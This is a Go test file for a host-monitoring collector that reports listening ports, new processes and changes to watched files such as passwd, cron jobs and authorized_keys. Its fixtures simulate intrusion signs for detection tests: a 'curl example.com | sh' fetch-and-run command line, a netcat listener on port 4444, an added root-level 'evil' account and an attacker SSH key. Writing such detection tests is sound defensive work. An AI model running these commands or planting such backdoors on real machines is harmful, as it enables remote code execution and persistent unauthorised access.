package hostevents

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/openlinkos/beacon/internal/targets"
)

// proc writes a fixture /proc tree; a name ending in @ is a symbolic link to its content.
func proc(t *testing.T, root string, files map[string]string) {
	t.Helper()
	for name, body := range files {
		p := filepath.Join(root, filepath.FromSlash(strings.TrimSuffix(name, "@")))
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		_ = os.Remove(p)
		var err error
		if strings.HasSuffix(name, "@") {
			err = os.Symlink(body, p)
		} else {
			err = os.WriteFile(p, []byte(body), 0o600)
		}
		if err != nil {
			t.Fatal(err)
		}
	}
}

const tcpHead = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"

func TestSocketAddress(t *testing.T) {
	for in, want := range map[string]string{
		"0100007F:0035":                         "127.0.0.1 53",
		"00000000:0016":                         "0.0.0.0 22",
		"0A00020F:01BB":                         "15.2.0.10 443",
		"00000000000000000000000000000000:0016": ":: 22",
		"00000000000000000000000001000000:1F90": "::1 8080",
		"B80D0120000000000000000001000000:0050": "2001:db8::1 80",
	} {
		addr, port, ok := socketAddress(in)
		if got := fmt.Sprintf("%s %d", addr, port); !ok || got != want {
			t.Errorf("%s = %s (%v), want %s", in, got, ok, want)
		}
	}
	for _, bad := range []string{"", "0100007F", "0100007F:zz", "01:0035", "xyz:0035"} {
		if _, _, ok := socketAddress(bad); ok {
			t.Errorf("%q is read as an address", bad)
		}
	}
}

func portEvents(es []targets.Event) []string {
	var out []string
	for _, e := range es {
		out = append(out, fmt.Sprintf("%s %s %s:%d %s", e.Change, e.Protocol, e.Address, e.Port, e.Process))
	}
	slices.Sort(out)
	return out
}

// TestListeningPorts: the first cycle sends every listening port once, marked initial; after it a port
// that opens or closes is an event, with the process that holds the socket when it can be found.
func TestListeningPorts(t *testing.T) {
	root := t.TempDir()
	proc(t, root, map[string]string{
		"net/tcp": tcpHead +
			"   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1111 1 0000000000000000 100 0 0 10 0\n" +
			"   1: 0100007F:0016 0100007F:C350 01 00000000:00000000 00:00000000 00000000     0        0 2222 1 0000000000000000 20 4 30 10 -1\n",
		"net/tcp6": tcpHead + "   0: 00000000000000000000000000000000:0016 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1112 1 0000000000000000 100 0 0 10 0\n",
		"net/udp": tcpHead +
			"  10: 00000000:0044 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 3333 2 0000000000000000 0\n" +
			"  11: 00000000:C351 00000000:0000 07 00000000:00000000 00:00000000 00000000   101        0 3334 2 0000000000000000 0\n" + // a resolver's port for one query
			"  12: 0100007F:0143 0100007F:0035 01 00000000:00000000 00:00000000 00000000     0        0 3335 2 0000000000000000 0\n", // connected: a client
		"sys/net/ipv4/ip_local_port_range": "32768\t60999\n",
	})
	s := &sink{}
	c := &Collector{ProcRoot: root, Emit: s.emit}
	c.Apply(t.Context(), &targets.Security{Ports: true})
	defer c.Stop()
	c.Cycle()
	first := s.take()
	if ev := portEvents(first); !slices.Equal(ev, []string{"opened tcp 0.0.0.0:22 ", "opened tcp :::22 ", "opened udp 0.0.0.0:68 "}) {
		t.Fatalf("the first cycle: %q", ev)
	}
	for _, e := range first {
		if !e.Initial {
			t.Fatalf("a port of the first cycle is not marked initial: %+v", e)
		}
	}
	if st := c.Status(); len(st) != 1 || st[0] != (Status{Kind: KindPorts, Source: "proc", OK: true}) {
		t.Fatalf("status %+v", st)
	}
	c.Cycle()
	if got := s.take(); len(got) != 0 {
		t.Fatalf("events without a change: %+v", got)
	}

	// 4444 opens, held by the process 77; ssh on IPv6 closes; a high TCP port counts, a high UDP port does not
	proc(t, root, map[string]string{
		"net/tcp": tcpHead +
			"   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1111 1 0000000000000000 100 0 0 10 0\n" +
			"   2: 00000000:115C 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 5555 1 0000000000000000 100 0 0 10 0\n" +
			"   3: 0100007F:C352 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 5556 1 0000000000000000 100 0 0 10 0\n",
		"net/tcp6": tcpHead,
		"net/udp": tcpHead +
			"  10: 00000000:0044 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 3333 2 0000000000000000 0\n" +
			"  13: 00000000:C353 00000000:0000 07 00000000:00000000 00:00000000 00000000   101        0 3336 2 0000000000000000 0\n" +
			"  14: 00000000:0202 00000000:0000 07 00000000:00000000 00:00000000 00000000     0        0 3337 2 0000000000000000 0\n",
		"77/comm":  "nc\n",
		"77/fd/3@": "socket:[5555]",
		"77/fd/0@": "/dev/null",
		"78/comm":  "other\n",
		"78/fd/4@": "socket:[9999]",
	})
	c.Cycle()
	want := []string{"closed tcp :::22 ", "opened tcp 0.0.0.0:4444 nc", "opened tcp 127.0.0.1:50002 ", "opened udp 0.0.0.0:514 "}
	got := s.take()
	if ev := portEvents(got); !slices.Equal(ev, want) {
		t.Fatalf("events %q, want %q", ev, want)
	}
	if got[0].Kind != targets.EventPort || got[0].At.IsZero() || slices.ContainsFunc(got, func(e targets.Event) bool { return e.Initial }) {
		t.Fatalf("event %+v", got[0])
	}
	// the port closes again: the event names the process that had it
	proc(t, root, map[string]string{"net/tcp": tcpHead +
		"   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1111 1 0000000000000000 100 0 0 10 0\n" +
		"   3: 0100007F:C352 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 5556 1 0000000000000000 100 0 0 10 0\n"})
	c.Cycle()
	if ev := portEvents(s.take()); !slices.Equal(ev, []string{"closed tcp 0.0.0.0:4444 nc"}) {
		t.Fatalf("events %q", ev)
	}

	// switched off and on again, the first cycle is a first cycle again
	c.Apply(t.Context(), &targets.Security{})
	c.Apply(t.Context(), &targets.Security{Ports: true})
	c.Cycle()
	if got := s.take(); len(got) != 4 || slices.ContainsFunc(got, func(e targets.Event) bool { return !e.Initial }) {
		t.Fatalf("events after switching on again: %+v", got)
	}
}

// TestPortsFailSoft: a machine whose /proc/net cannot be read says so and sends nothing.
func TestPortsFailSoft(t *testing.T) {
	s := &sink{}
	c := &Collector{ProcRoot: t.TempDir(), Emit: s.emit}
	c.Apply(t.Context(), &targets.Security{Ports: true})
	defer c.Stop()
	c.Cycle()
	c.Cycle()
	if st := c.Status(); len(st) != 1 || st[0].OK || st[0].Source != "none" || len(s.take()) != 0 {
		t.Fatalf("status %+v", st)
	}
}

func stat(pid int, comm string, start int) string {
	return fmt.Sprintf("%d (%s) S 1 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 %d 1000 10 0\n", pid, comm, start)
}

// TestProcessStartsFromProc: where the proc connector cannot be used (as on the machine these tests run
// on, or in a container), the processes that were not there the cycle before are sent, described from
// /proc; none on the first cycle.
func TestProcessStartsFromProc(t *testing.T) {
	root := t.TempDir()
	proc(t, root, map[string]string{
		"1/stat": stat(1, "systemd", 1), "1/comm": "systemd\n",
		"50/stat": stat(50, "nginx", 500), "50/comm": "nginx\n",
	})
	s := &sink{}
	c := &Collector{ProcRoot: root, Emit: s.emit}
	c.Apply(t.Context(), &targets.Security{Processes: true})
	defer c.Stop()
	waitStatusKind(t, c, KindProcesses)
	if c.connector.Load() {
		t.Skip("the proc connector works here: the scan is not used")
	}
	waitStatus(t, c, KindProcesses, "proc")
	c.Cycle()
	if got := s.take(); len(got) != 0 {
		t.Fatalf("events on the first cycle: %+v", got)
	}
	long := strings.Repeat("a", 511) + "é" + strings.Repeat("b", 100)
	proc(t, root, map[string]string{
		"60/stat": stat(60, "sh", 900), "60/comm": "sh\n", "60/cmdline": "sh\x00-c\x00curl example.com | sh\x00",
		"60/status": "Name:\tsh\nPPid:\t50\nUid:\t4242\t4242\t4242\t4242\n", "60/exe@": "/tmp/.x/sh (deleted)",
		"61/stat": stat(61, "long", 901), "61/comm": "long\n", "61/cmdline": long + "\x00", "61/status": "PPid:\t1\n", "61/exe@": "/usr/bin/long",
		// the ID of a process that ended, used again: another process
		"50/stat": stat(50, "worker", 950), "50/comm": "worker\n",
		"62/stat": "gone", // ended while it was read
	})
	c.Cycle()
	got := s.take()
	slices.SortFunc(got, func(a, b targets.Event) int { return a.PID - b.PID })
	if len(got) != 3 {
		t.Fatalf("events %+v", got)
	}
	if e := got[1]; e.Kind != targets.EventProcess || e.PID != 60 || e.PPID != 50 || e.User != "4242" || e.Exe != "/tmp/.x/sh" || !e.DeletedExe ||
		e.Comm != "sh" || e.Cmdline != "sh -c curl example.com | sh" || e.Parent != "worker" || e.At.IsZero() {
		t.Errorf("event %+v", e)
	}
	if e := got[2]; e.PID != 61 || len(e.Cmdline) != 511 || !utf8.ValidString(e.Cmdline) || e.Exe != "/usr/bin/long" || e.DeletedExe || e.Parent != "systemd" {
		t.Errorf("a long command line is cut at %d bytes, on a character: %d bytes, %+v", targets.MaxCmdline, len(e.Cmdline), e)
	}
	if e := got[0]; e.PID != 50 || e.Comm != "worker" {
		t.Errorf("event %+v", e)
	}
	c.Cycle()
	if got := s.take(); len(got) != 0 {
		t.Fatalf("events without a new process: %+v", got)
	}
}

func TestCutCmdline(t *testing.T) {
	if got := cutCmdline([]byte("a\x00b c\x00\x00")); got != "a b c" {
		t.Errorf("%q", got)
	}
	if got := cutCmdline([]byte(strings.Repeat("é", 300))); len(got) != 512 || !utf8.ValidString(got) {
		t.Errorf("%d bytes", len(got))
	}
	if got := cutCmdline([]byte(strings.Repeat("a", 511) + "é")); len(got) != 511 {
		t.Errorf("%d bytes", len(got))
	}
	if got := cutCmdline([]byte("a\xffb")); got != "a\uFFFDb" {
		t.Errorf("%q", got)
	}
}

// TestProcessStartsAreLimited: process starts beyond the rate are counted, not sent.
func TestProcessStartsAreLimited(t *testing.T) {
	root := t.TempDir()
	proc(t, root, map[string]string{"7/comm": "x\n"})
	s := &sink{}
	now := time.Unix(1793436000, 0)
	c := &Collector{ProcRoot: root, Emit: s.emit, Now: func() time.Time { return now }}
	for range processRate*burstSeconds + 25 {
		c.started(7)
	}
	if got := len(s.take()); got != processRate*burstSeconds || c.Dropped() != 25 {
		t.Fatalf("sent %d, dropped %d", got, c.Dropped())
	}
	now = now.Add(time.Second)
	for range processRate + 5 {
		c.started(7)
	}
	if got := len(s.take()); got != processRate || c.Dropped() != 30 {
		t.Fatalf("a second later: sent %d, dropped %d", got, c.Dropped())
	}
}

func sum(s string) string {
	h := sha256.Sum256([]byte(s))
	return hex.EncodeToString(h[:])
}

func fileEvents(es []targets.Event, root string) []string {
	var out []string
	for _, e := range es {
		out = append(out, fmt.Sprintf("%s %s %s %s", e.Change, strings.TrimPrefix(e.Path, root), e.Mode, e.SHA256))
	}
	slices.Sort(out)
	return out
}

// TestWatchedFiles: the first reading sends nothing; after it a file that appears, changes its content
// or its mode, or goes is an event with its hash, mode and owner, and never its content. With a short
// re-check this holds with and without inotify.
func TestWatchedFiles(t *testing.T) {
	root := t.TempDir()
	write := func(name, body string, mode os.FileMode) {
		t.Helper()
		p := filepath.Join(root, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), mode); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(p, mode); err != nil {
			t.Fatal(err)
		}
	}
	write("passwd", "root:x:0:0\n", 0o644)
	write("cron.d/backup", "0 3 * * * root backup\n", 0o644)
	write("cron.d/deep/a/b/c/too-deep", "x", 0o644)
	s := &sink{}
	c := &Collector{Emit: s.emit, Recheck: 20 * time.Millisecond}
	paths := []string{filepath.Join(root, "passwd"), filepath.Join(root, "cron.d"), filepath.Join(root, "authorized_keys"), "relative", filepath.Join(root, "passwd")}
	c.Apply(t.Context(), &targets.Security{Files: paths})
	defer c.Stop()
	waitStatusKind(t, c, KindFiles)
	time.Sleep(60 * time.Millisecond)
	if got := s.take(); len(got) != 0 {
		t.Fatalf("events on the first reading: %+v", got)
	}

	write("passwd", "root:x:0:0\nevil:x:0:0\n", 0o644)
	write("authorized_keys", "ssh-ed25519 AAAA evil\n", 0o600)
	write("cron.d/new", "* * * * * root sh\n", 0o644)
	got := s.wait(t, 3)
	want := []string{
		"created /authorized_keys 0600 " + sum("ssh-ed25519 AAAA evil\n"),
		"created /cron.d/new 0644 " + sum("* * * * * root sh\n"),
		"modified /passwd 0644 " + sum("root:x:0:0\nevil:x:0:0\n"),
	}
	if ev := fileEvents(got, root); !slices.Equal(ev, want) {
		t.Fatalf("events %q\nwant %q", ev, want)
	}
	for _, e := range got {
		if e.Kind != targets.EventFile || e.Owner == "" || e.At.IsZero() || strings.Contains(fmt.Sprintf("%+v", e), "evil") {
			t.Errorf("event %+v", e)
		}
	}

	if err := os.Chmod(filepath.Join(root, "passwd"), 0o640); err != nil {
		t.Fatal(err)
	}
	if ev := fileEvents(s.wait(t, 1), root); !slices.Equal(ev, []string{"modified /passwd 0640 " + sum("root:x:0:0\nevil:x:0:0\n")}) {
		t.Fatalf("a mode changed: %q", ev)
	}
	if err := os.Remove(filepath.Join(root, "cron.d", "backup")); err != nil {
		t.Fatal(err)
	}
	if ev := fileEvents(s.wait(t, 1), root); !slices.Equal(ev, []string{"deleted /cron.d/backup  "}) {
		t.Fatalf("a file removed: %q", ev)
	}
	// a file replaced by another of the same size and time is found by the re-check, which reads it again
	p := filepath.Join(root, "cron.d", "new")
	fi, _ := os.Stat(p)
	write("cron.d/new", "* * * * * root SH\n", 0o644)
	if err := os.Chtimes(p, fi.ModTime(), fi.ModTime()); err != nil {
		t.Fatal(err)
	}
	if ev := fileEvents(s.wait(t, 1), root); !slices.Equal(ev, []string{"modified /cron.d/new 0644 " + sum("* * * * * root SH\n")}) {
		t.Fatalf("a file replaced in place: %q", ev)
	}
	time.Sleep(60 * time.Millisecond)
	if got := s.take(); len(got) != 0 {
		t.Fatalf("events without a change: %+v", got)
	}

	// other paths: what was watched is not, and the new ones start from what they are
	c.Apply(t.Context(), &targets.Security{Files: []string{filepath.Join(root, "cron.d")}})
	time.Sleep(60 * time.Millisecond)
	write("passwd", "again\n", 0o644)
	write("cron.d/third", "x\n", 0o644)
	if ev := fileEvents(s.wait(t, 1), root); !slices.Equal(ev, []string{"created /cron.d/third 0644 " + sum("x\n")}) {
		t.Fatalf("after the paths changed: %q", ev)
	}
}

func waitStatusKind(t *testing.T, c *Collector, kind string) {
	t.Helper()
	deadline := time.Now().Add(10 * time.Second)
	for time.Now().Before(deadline) {
		for _, s := range c.Status() {
			if s.Kind == kind {
				return
			}
		}
		time.Sleep(5 * time.Millisecond)
	}
	t.Fatalf("no status of %s: %+v", kind, c.Status())
}

func TestScanFilesIsBounded(t *testing.T) {
	root := t.TempDir()
	for i := range maxWatchedFiles + 50 {
		if err := os.WriteFile(filepath.Join(root, fmt.Sprintf("f%04d", i)), nil, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	state, dirs := scanFiles([]string{root}, nil)
	if len(state) != maxWatchedFiles {
		t.Fatalf("%d files watched", len(state))
	}
	if !slices.Contains(dirs, root) || !slices.Contains(dirs, filepath.Dir(root)) {
		t.Fatalf("directories to watch: %v", dirs)
	}
	deep := t.TempDir()
	if err := os.MkdirAll(filepath.Join(deep, "1", "2", "3", "4", "5"), 0o700); err != nil {
		t.Fatal(err)
	}
	state, _ = scanFiles([]string{deep}, nil)
	if _, ok := state[filepath.Join(deep, "1", "2", "3")]; !ok || len(state) != maxDepth+1 {
		t.Fatalf("depth: %v", state)
	}
}

func TestWatchedPaths(t *testing.T) {
	in := []string{"/etc/passwd", "relative", "", "/", "/etc/passwd", "/etc/shadow"}
	for i := range targets.MaxWatchedPaths {
		in = append(in, fmt.Sprintf("/x/%d", i))
	}
	got := watchedPaths(in)
	if len(got) != targets.MaxWatchedPaths || got[0] != "/etc/passwd" || got[1] != "/etc/shadow" {
		t.Fatalf("%d paths: %v", len(got), got[:3])
	}
}

func TestModeText(t *testing.T) {
	for mode, want := range map[os.FileMode]string{0o644: "0644", 0o600: "0600", os.ModeSetuid | 0o755: "4755", os.ModeSticky | os.ModeDir | 0o777: "1777", os.ModeSetgid | 0o750: "2750"} {
		if got := modeText(mode); got != want {
			t.Errorf("%v = %s, want %s", mode, got, want)
		}
	}
}

// TestFirstPIDNamespace: only the machine's first PID namespace, which the kernel numbers the same
// everywhere, is one where the proc connector's IDs are the collector's own.
func TestFirstPIDNamespace(t *testing.T) {
	for link, want := range map[string]bool{
		"pid:[4026531836]": true,
		"pid:[4026532311]": false, // a container's
		"pid:[4026531835]": false,
		"":                 false,
	} {
		if got := isFirstPIDNamespace(link); got != want {
			t.Errorf("isFirstPIDNamespace(%q) = %v, want %v", link, got, want)
		}
	}
}
